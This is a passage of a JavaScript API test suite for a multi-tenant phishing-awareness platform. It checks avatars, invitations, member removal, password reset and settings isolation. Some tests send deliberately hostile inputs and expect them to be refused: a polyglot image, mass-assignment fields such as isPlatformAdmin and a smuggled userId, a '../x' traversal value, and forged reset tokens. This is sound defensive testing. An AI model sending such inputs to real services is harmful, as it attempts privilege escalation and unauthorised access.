  const polyglot = 'data:image/png;base64,' + Buffer.concat([Buffer.from(PNG.split(',')[1], 'base64'), Buffer.from(tail)]).toString('base64');
  const set = await api('/me/avatar', { method: 'PUT', body: JSON.stringify({ dataUrl: polyglot }) }, A);
  const stored = set.body?.avatarDataUrl;
  assert(set.status === 200 && typeof stored === 'string' && stored.startsWith('data:image/webp;base64,') && stored !== polyglot, `the caller can set their own avatar, stored re-encoded as a WebP (got ${set.status})`);
  assert(!Buffer.from(stored.split(',')[1], 'base64').includes(Buffer.from(tail)), 'whatever was appended to the image is gone');
  assert((await api('/me', {}, A)).body.avatarDataUrl === stored, 'and it is returned by /me (the profile page)');
  const session = (await api('/auth/me', {}, A)).body;
  assert(session.id === orgA.user.id && !('avatarDataUrl' in session), 'but no longer in the session (/auth/me, login): it made every load 20–40× heavier — photos come from /organizations/me/member-avatars');
  assert((await api('/organizations/me/member-avatars', {}, A)).body[orgA.user.id] === stored, "the top bar reads it from the members' photo map");
  const logged = (await api('/audit-log?limit=20', {}, A)).body;
  const entry = (logged.items ?? []).find((e) => e.action === 'PROFILE_UPDATED' && e.metadata?.changes?.avatar);
  assert(entry && entry.metadata.changes.avatar.to === 'nouvelle photo' && !JSON.stringify(entry).includes('base64'), 'the change is in the audit log — that the photo changed, never the image itself');

  // --- isolation: setting my avatar never touches, nor is visible to, another account ---
  assert((await api('/me', {}, B)).body.avatarDataUrl === null, "another account's own avatar is untouched");

  // --- removal goes back to initials ---
  const del = await api('/me/avatar', { method: 'DELETE' }, A);
  assert(del.status === 200 && del.body.avatarDataUrl === null && (await api('/me', {}, A)).body.avatarDataUrl === null, 'the avatar can be removed (back to the initials)');
  assert((await api('/me/avatar', { method: 'DELETE' })).status === 401, 'removing an avatar requires authentication too');
}

async function testMemberEmailAndAvatars(orgA, orgB) {
  console.log('\nMembers: sign-in address correction (re-typed password, both addresses told), colleagues\' photos');
  const stamp = Date.now();
  const A = orgA.accessToken;
  const PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';
  const mk = async (role, prefix) => (await createMember({ firstName: 'Mail', lastName: prefix, email: `${prefix}-${stamp}@example.com`, password: 'Password123!', role }, A)).body;
  const analyst = await mk('ANALYST', 'mailfix');
  const admin = await mk('ADMIN', 'mailadmin');
  const other = await mk('ANALYST', 'mailtaken');
  const change = (id, body, token = A) => api(`/users/${id}/email`, { method: 'PATCH', body: JSON.stringify(body) }, token);

  const wrong = await change(analyst.id, { email: `fixed-${stamp}@example.com`, password: 'not-my-password' });
  assert(wrong.status === 403 && wrong.body.code === 'INVALID_PASSWORD', `the actor must re-type their own password (got ${wrong.status})`);
  assert((await api('/auth/me', {}, A)).status === 200, 'a mistyped password never signs the actor out (403, not 401)');
  assert((await change(analyst.id, { email: 'not-an-address', password: 'password123' })).status === 400, 'an invalid address is refused');
  assert((await change(analyst.id, { email: other.email, password: 'password123' })).status === 409, 'an address already used by another account is refused (409)');
  assert((await change(analyst.id, { email: analyst.email.toUpperCase(), password: 'password123' })).status === 400, 'the same address (case aside) is not a change');
  assert((await change(analyst.id, { email: `x-${stamp}@example.com`, password: 'password123', role: 'OWNER' })).status === 400, 'no other field is accepted');

  const openBefore = await login(analyst.email, 'Password123!');
  const done = await change(analyst.id, { email: `  Fixed-${stamp}@Example.com `, password: 'password123' });
  assert(done.status === 200 && done.body.email === `fixed-${stamp}@example.com`, `the owner corrects the address, normalised (got ${done.status} ${JSON.stringify(done.body?.email)})`);
  // Sign-in is rate-limited (10/min): in a long run these two attempts can land in a full window — wait it out like login().
  const attempt = async (email) => {
    for (let i = 0; i < 4; i += 1) {
      const res = await api('/auth/login', { method: 'POST', body: JSON.stringify({ email, password: 'Password123!' }) });
      if (res.status !== 429) return res;
      await new Promise((resolve) => setTimeout(resolve, 20_000));
    }
    return { status: 429 };
  };
  assert((await attempt(`fixed-${stamp}@example.com`)).status < 300, 'the member signs in with the new address, same password');
  assert((await attempt(analyst.email)).status === 401, 'the old address no longer signs in');
  const revoked = await api('/auth/me', {}, openBefore.accessToken);
  assert(revoked.status === 401 && revoked.body?.code === 'SESSION_REVOKED', `a session the member had open before the correction is ended (got ${revoked.status} ${revoked.body?.code})`);

  const adminSession = await login(admin.email, 'Password123!');
  assert((await change(orgA.user.id, { email: `owner-${stamp}@example.com`, password: 'Password123!' }, adminSession.accessToken)).status === 403, "an ADMIN cannot change an OWNER's address");
  const analystSession = await login(`fixed-${stamp}@example.com`, 'Password123!');
  assert((await change(other.id, { email: `y-${stamp}@example.com`, password: 'Password123!' }, analystSession.accessToken)).status === 403, 'a member without « Modifier les utilisateurs » cannot correct anyone');
  assert((await change(analyst.id, { email: `z-${stamp}@example.com`, password: 'password123' }, orgB.accessToken)).status === 404, "another organisation's owner cannot reach this member");

  // --- colleagues' photos: visible to the members of the same organisation, nobody else ---
  const ownerPhoto = (await api('/me/avatar', { method: 'PUT', body: JSON.stringify({ dataUrl: PNG }) }, A)).body.avatarDataUrl;
  const seen = await api('/organizations/me/member-avatars', {}, analystSession.accessToken);
  assert(seen.status === 200 && typeof ownerPhoto === 'string' && seen.body[orgA.user.id] === ownerPhoto, "a colleague (an ANALYST, no special permission) sees the owner's photo");
  assert(!(orgA.user.id in (await api('/organizations/me/member-avatars', {}, orgB.accessToken)).body), "another organisation never gets this organisation's photos");
  assert(!(analyst.id in seen.body), 'only members who set a photo appear');
  assert((await api('/organizations/me/member-avatars')).status === 401, 'the photos require being signed in');
  await api('/me/avatar', { method: 'DELETE' }, A);
  assert(!(orgA.user.id in (await api('/organizations/me/member-avatars', {}, analystSession.accessToken)).body), 'a removed photo disappears for colleagues too');
}


/**
 * Members: invitations (one-time link, expiry-proof, refresh/resend/withdraw), per-organization removal, the role hierarchy, the last owner
 * under concurrency, one account in two organizations, billing as the OWNER's, the pending-erasure date, paging. Everything on throw-away
 * organizations created here and erased at the end (request by the owner, execution by the platform admin) — the audit's S1–S4.
 */
async function testMemberInvitationsAndRemoval() {
  console.log('\nMembers: invitations, removal per organization, role hierarchy, last owner, shared account, billing, paging');
  const stamp = Date.now();
  const PW = 'Password123!';
  const created = [];
  const tokenOf = (url) => new URL(url).searchParams.get('token');
  const invite = (token, emails, role = 'ANALYST', extra = {}) => api('/users/invitations', { method: 'POST', body: JSON.stringify({ emails, role, ...extra }) }, token);
  const accept = (link, body) => api(`/public/invitations/${tokenOf(link)}/accept`, { method: 'POST', body: JSON.stringify(body) });
  const owner = await signup('Inv Owner', `Inv A ${stamp}`, `inv-a-${stamp}@example.com`);
  const other = await signup('Inv Other', `Inv B ${stamp}`, `inv-b-${stamp}@example.com`);
  created.push({ owner, name: `Inv A ${stamp}` }, { owner: other, name: `Inv B ${stamp}` });
  const A = owner.accessToken, B = other.accessToken;
  try {
    assert((await api('/users', { method: 'POST', body: JSON.stringify({ firstName: 'X', lastName: 'Y', email: `old-${stamp}@example.com`, password: PW, role: 'ANALYST' }) }, A)).status === 404, 'no endpoint lets an administrator type somebody else\'s password any more');

    const memberEmail = `inv-m1-${stamp}@example.com`;
    const inv = await invite(A, [memberEmail, 'not-an-email', memberEmail.toUpperCase()]);
    const results = inv.body?.results ?? [];
    assert((inv.status === 200 || inv.status === 201) && results.length === 2 && results[1].status === 'INVALID', 'a bad address never blocks the good one, and duplicates collapse', inv.body);
    const link = results[0]?._devAcceptUrl;
    assert(Boolean(link), 'the one-time link comes back outside production only (_devAcceptUrl)');
    const pending = (await api('/users/invitations', {}, A)).body;
    assert(pending.length === 1 && pending[0].state === 'PENDING' && !JSON.stringify(pending).includes(tokenOf(link)), 'the pending list shows the invitation and never its token');
    const preview = await api(`/public/invitations/${tokenOf(link)}`);
    assert(preview.status === 200 && preview.body.email === memberEmail && preview.body.accountExists === false && !JSON.stringify(preview.body).includes(owner.user.id), 'the public preview names the organization and address, no internal id');
    assert((await accept(link, { password: PW })).status === 400, 'a new account must give its name');
    assert((await accept(link, { firstName: 'Mia', lastName: 'Un', password: 'short' })).status === 400, 'the password policy applies');
    assert((await accept(link, { firstName: 'Mia', lastName: 'Un', password: PW })).status === 200, 'accepting creates the account');
    assert((await accept(link, { firstName: 'Mia', lastName: 'Un', password: PW })).status === 400, 'a link works once');
    const member = await login(memberEmail, PW);
    assert(member.user.role === 'ANALYST' && member.user.tenantId === owner.user.tenantId, 'the new member signs in with the password they chose, with the invited role');
    assert((await invite(A, [memberEmail])).body.results[0].status === 'ALREADY_MEMBER', 'inviting an active member is refused as a duplicate');

    const again = `inv-e1-${stamp}@example.com`;
    const first = (await invite(A, [again])).body.results[0];
    const second = (await invite(A, [again])).body.results[0];
    assert(second.status === 'REFRESHED' && second.invitationId === first.invitationId && (await api(`/public/invitations/${tokenOf(first._devAcceptUrl)}`)).status === 400, 'inviting again refreshes the invitation and voids the previous link');
    const resent = await api(`/users/invitations/${first.invitationId}/resend`, { method: 'POST' }, A);
    assert(resent.status === 200 && (await api(`/public/invitations/${tokenOf(second._devAcceptUrl)}`)).status === 400, 'resending voids the previous link too');
    assert((await api(`/users/invitations/${first.invitationId}`, { method: 'DELETE' }, B)).status === 404 && (await api('/users/invitations', {}, B)).body.length === 0, 'another organization cannot see, withdraw or resend it (404)');
    assert((await api(`/users/invitations/${first.invitationId}`, { method: 'DELETE' }, A)).status === 200 && (await api(`/public/invitations/${tokenOf(resent.body._devAcceptUrl)}`)).status === 400, 'a withdrawn invitation is dead');

    const admInv = (await invite(A, [`inv-adm-${stamp}@example.com`], 'ADMIN')).body.results[0];
    await accept(admInv._devAcceptUrl, { firstName: 'Ad', lastName: 'Min', password: PW });
    const adminS = await login(`inv-adm-${stamp}@example.com`, PW);
    assert((await invite(adminS.accessToken, [`inv-x-${stamp}@example.com`], 'OWNER')).status === 403, 'an ADMIN cannot invite an OWNER');
    assert((await invite(adminS.accessToken, [`inv-x-${stamp}@example.com`], 'ANALYST', { permissionGrants: ['smtp.edit'] })).status === 403, 'an ADMIN cannot hand out custom permissions');
    assert((await invite(member.accessToken, [`inv-z-${stamp}@example.com`])).status === 403, 'an ANALYST cannot invite');
    assert((await invite(A, [`inv-k-${stamp}@example.com`], 'ANALYST', { permissionGrants: ['not.real'] })).status === 400, 'an unknown permission key is a 400');

    const o2Inv = (await invite(A, [`inv-o2-${stamp}@example.com`], 'OWNER')).body.results[0];
    await accept(o2Inv._devAcceptUrl, { firstName: 'Own', lastName: 'Er2', password: PW });
    const o2 = await login(`inv-o2-${stamp}@example.com`, PW);
    assert((await api(`/users/${o2.user.id}`, { method: 'DELETE' }, adminS.accessToken)).status === 403, 'an ADMIN cannot remove an OWNER');
    assert((await api(`/users/${o2.user.id}`, { method: 'PATCH', body: JSON.stringify({ firstName: 'Hacked' }) }, adminS.accessToken)).status === 403, 'an ADMIN cannot rename an OWNER');
    assert((await api(`/users/${member.user.id}`, { method: 'PATCH', body: JSON.stringify({ isActive: false }) }, A)).status === 400, 'the old global isActive switch is gone');

    const countBefore = (await api('/organizations/mine', {}, A)).body[0].memberCount;
    assert((await api(`/users/${member.user.id}`, { method: 'DELETE' }, adminS.accessToken)).status === 200, 'an ADMIN removes an ANALYST');
    assert((await api('/organizations/mine', {}, A)).body[0].memberCount === countBefore - 1, 'the member count follows');
    assert((await api('/users', {}, member.accessToken)).status === 403, 'the removed member\'s open session stops at once');
    assert((await api('/auth/login', { method: 'POST', body: JSON.stringify({ email: memberEmail, password: PW }) })).status === 401, 'signing in again: no organization left');
    const back = (await invite(A, [memberEmail])).body.results[0];
    assert((await accept(back._devAcceptUrl, { password: PW })).body?.accountCreated === false, 'a removed member comes back by invitation, with the same account');

    const shared = (await invite(A, [`inv-b-${stamp}@example.com`])).body.results[0];
    assert((await api(`/public/invitations/${tokenOf(shared._devAcceptUrl)}`)).body.accountExists === true, 'only the link holder learns the account exists');
    const wrong = await accept(shared._devAcceptUrl, { password: 'WrongPassword1!' });
    assert(wrong.status === 403 && wrong.body.code === 'INVALID_PASSWORD' && (await api(`/public/invitations/${tokenOf(shared._devAcceptUrl)}`)).status === 200, 'an existing account must prove it with its password; a wrong one does not burn the link');
    assert((await accept(shared._devAcceptUrl, { password: 'password123' })).status === 200 && (await api('/organizations/mine', {}, B)).body.length === 2, 'the account now belongs to both organizations');
    assert((await api(`/users/${other.user.id}`, { method: 'DELETE' }, A)).status === 200, 'organization A removes that account');
    const bAfter = await api('/organizations/mine', {}, B);
    assert(bAfter.status === 200 && bAfter.body.length === 1 && (await api('/users', {}, B)).status === 200, 'the account is untouched in B — removal is per organization (the audit\'s S1)');

    const [r1, r2] = await Promise.all([api(`/users/${o2.user.id}`, { method: 'DELETE' }, A), api(`/users/${owner.user.id}`, { method: 'DELETE' }, o2.accessToken)]);
    const codes = [r1.status, r2.status].sort();
    assert(codes[0] === 200 && codes[1] === 403, 'two owners removing each other at the same instant: exactly one succeeds', [r1.status, r2.status]);

    assert((await api('/billing/portal', { method: 'POST' }, adminS.accessToken)).status === 403 && (await api('/billing/checkout', { method: 'POST', body: JSON.stringify({ plan: 'pro', employees: 10, billing: 'monthly' }) }, adminS.accessToken)).status === 403, 'billing (portal, checkout) is the OWNER\'s: an ADMIN gets 403');

    const profile = await api('/organizations/me', {}, B);
    assert(profile.body.deletionScheduledAt === null, 'no erasure pending: the profile says null');
    assert((await api('/organizations/me/deletion-request', { method: 'POST', body: JSON.stringify({ confirmName: `Inv B ${stamp}`, password: 'password123' }) }, B)).status < 300, 'the owner asks for the erasure');
    assert(typeof (await api('/organizations/me', {}, B)).body.deletionScheduledAt === 'string', 'the profile now carries the scheduled date (every manager sees the banner)');
    const row = (await api('/organizations/mine', {}, B)).body[0];
    assert(typeof row.deletionScheduledAt === 'string' && row.subscription && !JSON.stringify(row).toLowerCase().includes('stripe'), 'the portfolio row carries it and the commercial state, never a Stripe identifier');
    await api('/organizations/me/deletion-request', { method: 'DELETE' }, B);

    // The global rate limit (120/min per IP) is reached here when the suite runs fast: wait out a 429 once, as elsewhere in this file.
    const patient = async (path) => {
      const first = await api(path, {}, A);
      if (first.status !== 429) return first;
      await new Promise((resolve) => setTimeout(resolve, 61_000));
      return api(path, {}, A);
    };
    const page = await patient('/users?limit=1&offset=0');
    assert(page.status === 200 && Array.isArray(page.body.items) && page.body.items.length === 1 && page.body.total >= 2, 'members can be paged server-side (items + total)');
    assert((await patient(`/users?search=${encodeURIComponent('inv-m1')}`)).body.items.every((m) => m.email.includes('inv-m1')), 'and searched by name or address');
    assert((await patient(`/users?search=${encodeURIComponent('%')}`)).body.total === 0, 'a "%" typed in the search is a character, not a wildcard');
    assert(Array.isArray((await api('/users', {}, A)).body), 'without parameters the list is the plain array it always was');
    const audit = await api('/audit-log?limit=5', {}, A);
    assert(audit.body?.retentionDays >= 90, 'the audit log says how long it is kept (retentionDays)');
  } finally {
    const admin = await adminLogin();
    for (const c of created) {
      // Whoever is still an active OWNER asks for the erasure (the concurrency check above leaves exactly one of the two owners of A);
      // the platform admin executes it.
      const orgId = c.owner.user.tenantId;
      for (const candidate of [{ email: c.owner.user.email, password: 'password123' }, { email: `inv-o2-${stamp}@example.com`, password: PW }]) {
        // login() waits out the sign-in rate limit (10/min) instead of failing: a skipped clean-up would leave a throw-away organization behind.
        let session = null;
        try { session = await login(candidate.email, candidate.password); } catch { continue; }
        if (session.user.tenantId !== orgId) continue;
        const asked = await api('/organizations/me/deletion-request', { method: 'POST', body: JSON.stringify({ confirmName: c.name, password: candidate.password }) }, session.accessToken);
        if (asked.status < 300) break;
      }
      await api(`/admin/organizations/deletion-requests/${orgId}/execute`, { method: 'POST' }, admin.accessToken);
    }
  }
}

async function testPasswordReset() {
  console.log('\nForgot password: same answer whether the account exists or not, one-time links only, strong enough password');
  const stamp = Date.now();
  const known = await signup(`Reset Owner ${stamp}`, `Reset Org ${stamp}`, `reset-${stamp}@example.com`);
  const ask = (email) => api('/auth/forgot-password', { method: 'POST', body: JSON.stringify({ email }) });
  const forKnown = await ask(known.user.email);
  const forUnknown = await ask(`nobody-${stamp}@example.com`);
  assert(forKnown.status === 200 && forUnknown.status === 200 && JSON.stringify(forKnown.body) === JSON.stringify(forUnknown.body), 'an existing and an unknown address get exactly the same answer (no account enumeration)');
  assert((await ask('not-an-address')).status === 400, 'an invalid address is refused');
  assert((await api('/auth/forgot-password', { method: 'POST', body: JSON.stringify({ email: known.user.email, userId: known.user.id }) })).status === 400, 'no other field is accepted');
  const forged = await api('/auth/reset-password', { method: 'POST', body: JSON.stringify({ token: 'x'.repeat(43), password: 'NewPassword123!' }) });
  assert(forged.status === 400 && forged.body?.code === 'RESET_LINK_INVALID', `a made-up link is refused (got ${forged.status} ${forged.body?.code})`);
  assert((await api('/auth/reset-password', { method: 'POST', body: JSON.stringify({ token: 'x'.repeat(43), password: 'short' }) })).status === 400, 'a password under 8 characters is refused');
  assert((await api('/auth/me', {}, known.accessToken)).status === 200, 'asking for a link changes nothing by itself: the current password and sessions stay valid');
}

async function testPersonalVsOrganizationSettings(orgA, orgB) {
  console.log('\nSettings refactor: personal (/me) vs organization scope — isolation, mass assignment, notification wiring, the mandatory multi-org test');
  const stamp = Date.now();

  // --- /me is the caller's own account, never someone else's, and never trusts a body field for it ---
  const meA = (await api('/me', {}, orgA.accessToken)).body;
  assert(meA.id === orgA.user.id && meA.email === orgA.user.email, '/me returns the CALLING user, derived from the token alone');
  assert(!('passwordHash' in meA) && !('mfaSecret' in meA) && !('permissionGrants' in meA), '/me never leaks credential/internal fields');

  const massAssign = await api('/me', { method: 'PUT', body: JSON.stringify({ firstName: 'Should', lastName: 'StillWork', role: 'OWNER', organizationId: orgB.user.tenantId, isPlatformAdmin: true }) }, orgA.accessToken);
  assert(massAssign.status === 400, 'PUT /me rejects unknown fields outright (role/organizationId/isPlatformAdmin) — not silently ignored-then-trusted, a 400');
  const nameOnly = await api('/me', { method: 'PUT', body: JSON.stringify({ firstName: 'Renamed', lastName: `${stamp}` }) }, orgA.accessToken);
  assert(nameOnly.status === 200 && nameOnly.body.name === `Renamed ${stamp}`, 'PUT /me DOES accept the legitimate personal fields, firstName/lastName, which merge into one `name`');
  const lastNameOnly = await api('/me', { method: 'PUT', body: JSON.stringify({ lastName: `${stamp}Bis` }) }, orgA.accessToken);
  assert(lastNameOnly.status === 200 && lastNameOnly.body.name === `Renamed ${stamp}Bis`, 'sending only lastName preserves the existing firstName rather than blanking it');
  assert((await api('/auth/me', {}, orgB.accessToken)).body.name !== `Renamed ${stamp}Bis`, "renaming org A's user never touches org B's user");
  // Each part is stored as typed: a compound first name survives a re-read (it used to be re-split at the first space).
  const compound = await api('/me', { method: 'PUT', body: JSON.stringify({ firstName: '  Marie   Claire ', lastName: 'Dupont' }) }, orgA.accessToken);
  const reread = (await api('/me', {}, orgA.accessToken)).body;
  assert(compound.status === 200 && reread.firstName === 'Marie Claire' && reread.lastName === 'Dupont' && reread.name === 'Marie Claire Dupont', `a compound first name is kept as typed, spaces normalised (got ${JSON.stringify([reread.firstName, reread.lastName, reread.name])})`);
  const nameLog = ((await api('/audit-log?limit=20', {}, orgA.accessToken)).body.items ?? []).find((e) => e.action === 'PROFILE_UPDATED' && e.metadata?.changes?.firstName?.to === 'Marie Claire');
  assert(nameLog && nameLog.actorEmail === orgA.user.email && nameLog.metadata.changes.lastName?.to === 'Dupont', 'a change of one\'s own name is in the audit log, from → to, with its author');
  const blank = await api('/me', { method: 'PUT', body: JSON.stringify({ firstName: '   ' }) }, orgA.accessToken);
  assert(blank.status === 400 && (await api('/me', {}, orgA.accessToken)).body.firstName === 'Marie Claire', 'a first name of spaces is refused (400) — never a blank that shifts the last name into its place');
  const tooLong = await api('/me', { method: 'PUT', body: JSON.stringify({ firstName: 'a'.repeat(200), lastName: 'b'.repeat(200) }) }, orgA.accessToken);
  assert(tooLong.status === 400 && tooLong.body.fields?.firstName && tooLong.body.fields?.lastName, `an over-long name is a 400 naming the fields, never a 500 (got ${tooLong.status})`);
  assert((await api('/me', { method: 'PUT', body: JSON.stringify({ lastName: '' }) }, orgA.accessToken)).status === 200 && (await api('/me', {}, orgA.accessToken)).body.name === 'Marie Claire', 'a last name may be emptied (single-name people exist); the displayed name follows');
  await api('/me', { method: 'PUT', body: JSON.stringify({ firstName: 'Renamed', lastName: `${stamp}Bis` }) }, orgA.accessToken);

  // --- personal preferences: default, round-trip, mass-assignment-proof, and isolated per account ---
  assert(JSON.stringify((await api('/me/preferences', {}, orgB.accessToken)).body) === JSON.stringify({ theme: 'SYSTEM' }), 'a fresh account has the documented preference defaults (the theme only: no personal language nor time zone is stored)');
  const smuggled = await api('/me/preferences', { method: 'PUT', body: JSON.stringify({ theme: 'DARK', userId: orgB.user.id }) }, orgA.accessToken);
  assert(smuggled.status === 400, 'a smuggled userId field is rejected outright (400) — the whole request, not silently dropped-then-applied');
  assert((await api('/me/preferences', { method: 'PUT', body: JSON.stringify({ theme: 'DARK', language: 'en' }) }, orgA.accessToken)).status === 400, 'a personal language is no longer accepted (nothing reads it: not stored any more)');
  const prefUpdate = await api('/me/preferences', { method: 'PUT', body: JSON.stringify({ theme: 'DARK' }) }, orgA.accessToken);
  assert(prefUpdate.status === 200 && prefUpdate.body.theme === 'DARK' && JSON.stringify(prefUpdate.body) === JSON.stringify({ theme: 'DARK' }), `preferences saved for the caller (got ${prefUpdate.status})`);
  assert(JSON.stringify((await api('/me/preferences', {}, orgB.accessToken)).body) === JSON.stringify({ theme: 'SYSTEM' }), "org B's preferences are unaffected by org A's own change — there is no id parameter through which one account could ever reach another's");
  const orgANameBeforePrefChange = (await api('/organizations/me', {}, orgA.accessToken)).body.name;
  assert(typeof orgANameBeforePrefChange === 'string' && orgANameBeforePrefChange.length > 0, "changing a PERSONAL preference never touches the organization's own name/settings (organization still reads back fine)");

  // --- guided tour: personal, starts by itself only for an account never offered it, never reopened by a stale write ---
  const tourFresh = (await api('/me/tour', {}, orgB.accessToken)).body;
  assert(tourFresh.status === 'NOT_STARTED' && tourFresh.autoStart === true && tourFresh.resumable === false, `a new account is offered the tour (got ${JSON.stringify(tourFresh)})`);
  const tourStep = await api('/me/tour', { method: 'PUT', body: JSON.stringify({ status: 'IN_PROGRESS', stepId: 'academy' }) }, orgB.accessToken);
  assert(tourStep.status === 200 && tourStep.body.status === 'IN_PROGRESS' && tourStep.body.stepId === 'academy' && tourStep.body.autoStart === false && tourStep.body.resumable === true, `progress is saved on the account (got ${JSON.stringify(tourStep.body)})`);
  assert((await api('/me/tour', {}, orgA.accessToken)).body.autoStart === true, "org A's tour is unaffected by org B's progress: there is no id through which one account could reach another");
  assert((await api('/me/tour', { method: 'PUT', body: JSON.stringify({ status: 'DISMISSED', stepId: 'academy' }) }, orgB.accessToken)).body.resumable === true, 'a tour left half-way can be resumed');
  const tourDone = await api('/me/tour', { method: 'PUT', body: JSON.stringify({ status: 'COMPLETED', stepId: 'academy' }) }, orgB.accessToken);
  assert(tourDone.body.status === 'COMPLETED' && tourDone.body.stepId === null && tourDone.body.resumable === false && tourDone.body.autoStart === false, `a finished tour keeps no step and never starts by itself again (got ${JSON.stringify(tourDone.body)})`);
  assert((await api('/me/tour', { method: 'PUT', body: JSON.stringify({ status: 'IN_PROGRESS', stepId: 'risk' }) }, orgB.accessToken)).body.status === 'COMPLETED', 'a late write from a stale tab does not reopen a finished tour');
  assert((await api('/me/tour', { method: 'PUT', body: JSON.stringify({ status: 'IN_PROGRESS', stepId: 'welcome', restart: true }) }, orgB.accessToken)).body.status === 'IN_PROGRESS', 'an explicit replay reopens it');
  assert((await api('/me/tour', { method: 'PUT', body: JSON.stringify({ status: 'IN_PROGRESS', stepId: '../x' }) }, orgB.accessToken)).status === 400, 'a malformed step id is refused');
  assert((await api('/me/tour', { method: 'PUT', body: JSON.stringify({ status: 'IN_PROGRESS', userId: orgA.user.id }) }, orgB.accessToken)).status === 400, 'no field can name another account');

  // --- notification preferences: default true, and genuinely gate delivery (not decorative) ---
  assert(JSON.stringify((await api('/me/notifications', {}, orgA.accessToken)).body) === JSON.stringify({ campaignCompleted: true, realPhishingReport: true, programApprovalNeeded: true }), 'notification preferences default to the current (opted-in) behaviour');

  const optedOutEmail = `settings-optout-${stamp}@example.com`;
  const optedOutCreate = await createMember({ firstName: 'Opt', lastName: 'Out', email: optedOutEmail, password: 'Password123!', role: 'ANALYST', permissionGrants: ['campaigns.create', 'campaigns.launch', 'campaigns.view', 'employees.create', 'templates.view', 'reports.view'] }, orgA.accessToken);
  assert(optedOutCreate.status === 201 || optedOutCreate.status === 200, `a second member of org A was created for the notification test (got ${optedOutCreate.status})`);
  const optedOutSession = await login(optedOutEmail, 'Password123!');
  const optOut = await api('/me/notifications', { method: 'PUT', body: JSON.stringify({ realPhishingReport: false }) }, optedOutSession.accessToken);
  assert(optOut.status === 200 && optOut.body.realPhishingReport === false, 'the second member opts out of real-report notifications for themselves only');
  assert((await api('/me/notifications', {}, orgA.accessToken)).body.realPhishingReport === true, "org A's OWNER (a different account) keeps the default — one member's preference never affects another's");

  const prefReporter = (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `notif-pref-${stamp}@example.com`, firstName: 'Pref', lastName: 'Test' }) }, optedOutSession.accessToken)).body;
  await api('/report-button/report', { method: 'POST', body: JSON.stringify({ reportKey: await reportKeyOf(orgA.accessToken), reporterEmail: prefReporter.email, subject: `Pref report ${stamp}`, senderEmail: `attacker-${stamp}@evil.example`, source: 'OUTLOOK' }) });
  const optedOutNotifications = (await api('/notifications?limit=50', {}, optedOutSession.accessToken)).body.items;
  assert(!optedOutNotifications.some((n) => n.type === 'REAL_PHISHING_REPORT' && n.title.includes(`Pref report ${stamp}`)), 'a member who opted out never receives that real-report notification — the preference is genuinely enforced, not decorative');
  assert((await api('/notifications?limit=50', {}, orgA.accessToken)).body.items.some((n) => n.type === 'REAL_PHISHING_REPORT' && n.title.includes(`Pref report ${stamp}`)), "…while the organisation's owner, who did not opt out, still receives it");

  // --- organization general fields: country (ISO) and time zone (IANA), validated server-side; sector/size are no longer accepted ---
  const generalBefore = (await api('/organizations/me', {}, orgA.accessToken)).body;
  const generalUpdate = await api('/organizations/me', { method: 'PATCH', body: JSON.stringify({ country: 'BE', timezone: 'Europe/Brussels' }) }, orgA.accessToken);
  assert(generalUpdate.status === 200 && generalUpdate.body.country === 'BE' && generalUpdate.body.timezone === 'Europe/Brussels', 'organization country and time zone save correctly');
  const orgBRow = (await api('/organizations/me', {}, orgB.accessToken)).body;
  assert(!(orgBRow.country === 'BE' && orgBRow.timezone === 'Europe/Brussels' && orgBRow.id === generalUpdate.body.id), "org A's location never leaks into org B's organization row");
  assert((await api('/organizations/me', { method: 'PATCH', body: JSON.stringify({ country: 'other' }) }, orgA.accessToken)).status === 400, 'a country outside the ISO list is refused with 400 (never a 500)');
  assert((await api('/organizations/me', { method: 'PATCH', body: JSON.stringify({ timezone: 'Paris' }) }, orgA.accessToken)).status === 400, 'a time zone that is not an IANA identifier is refused with 400');
  assert((await api('/organizations/me', { method: 'PATCH', body: JSON.stringify({ name: 'x'.repeat(300) }) }, orgA.accessToken)).status === 400, 'an organisation name over 120 characters is refused with 400 (never a 500)');
  assert((await api('/organizations/me', { method: 'PATCH', body: JSON.stringify({ name: '   ' }) }, orgA.accessToken)).status === 400, 'a blank organisation name is refused');
  assert((await api('/organizations/me', { method: 'PATCH', body: JSON.stringify({ industry: 'Fintech' }) }, orgA.accessToken)).status === 400, 'sector is no longer a setting (refused, not silently stored)');
  assert((await api('/organizations/me', { method: 'PATCH', body: JSON.stringify({ requireMfa: true }) }, orgA.accessToken)).status === 400, 'the MFA policy is not an identity setting: PATCH /organizations/me refuses it (dedicated endpoint)');
  const profileKeys = Object.keys((await api('/organizations/me', {}, orgA.accessToken)).body);
  assert(!profileKeys.some((k) => ['stripeCustomerId', 'stripeSubscriptionId', 'requestedPlan', 'gamificationSettings', 'logoDataUrl', 'deletionRequestedBy'].includes(k)), 'GET /organizations/me is a profile: no billing ids, other modules\' settings nor raw logo', profileKeys);
  const changedAudit = await api('/audit-log?limit=20', {}, orgA.accessToken);
  assert(JSON.stringify(changedAudit.body).includes('Europe/Brussels'), 'the audit log says what changed (time zone from → to)');
  await api('/organizations/me', { method: 'PATCH', body: JSON.stringify({ country: generalBefore.country, timezone: generalBefore.timezone }) }, orgA.accessToken);

  // --- organization security policy (requireMfa) — an ANALYST cannot change it, but CAN still manage their own MFA ---
  const analyst = await login('analyst@humely.io', 'password');
  const policyDenied = await api('/organizations/me/security-policy', { method: 'PUT', body: JSON.stringify({ requireMfa: true }) }, analyst.accessToken);
  assert(policyDenied.status === 403, 'an ANALYST cannot change the organization MFA policy');
  const ownMfaSetup = await api('/auth/mfa/setup', { method: 'POST' }, analyst.accessToken);
  assert(ownMfaSetup.status === 200 || ownMfaSetup.status === 201, "the same ANALYST can still start enrolling THEIR OWN MFA — the organization policy and personal MFA are enforced completely independently");

  // --- THE mandatory test (spec §78/§59): personal changes survive an organization switch untouched, and vice-versa ---
  const platformAdmin = await adminLogin();
  const homeOrgId = platformAdmin.user.tenantId;
  const homeOrgBefore = (await api('/organizations/me', {}, platformAdmin.accessToken)).body;

  const themeBefore = await api('/me/preferences', { method: 'PUT', body: JSON.stringify({ theme: 'DARK' }) }, platformAdmin.accessToken);
  assert(themeBefore.status === 200 && themeBefore.body.theme === 'DARK', 'User A sets personal preferences while in Organization A');

  const orgBCreate = await api('/organizations', { method: 'POST', body: JSON.stringify({ name: `Critical Test Org ${stamp}` }) }, platformAdmin.accessToken);
  assert(orgBCreate.status === 200 || orgBCreate.status === 201, 'a second organization is created for User A (multi-org)');
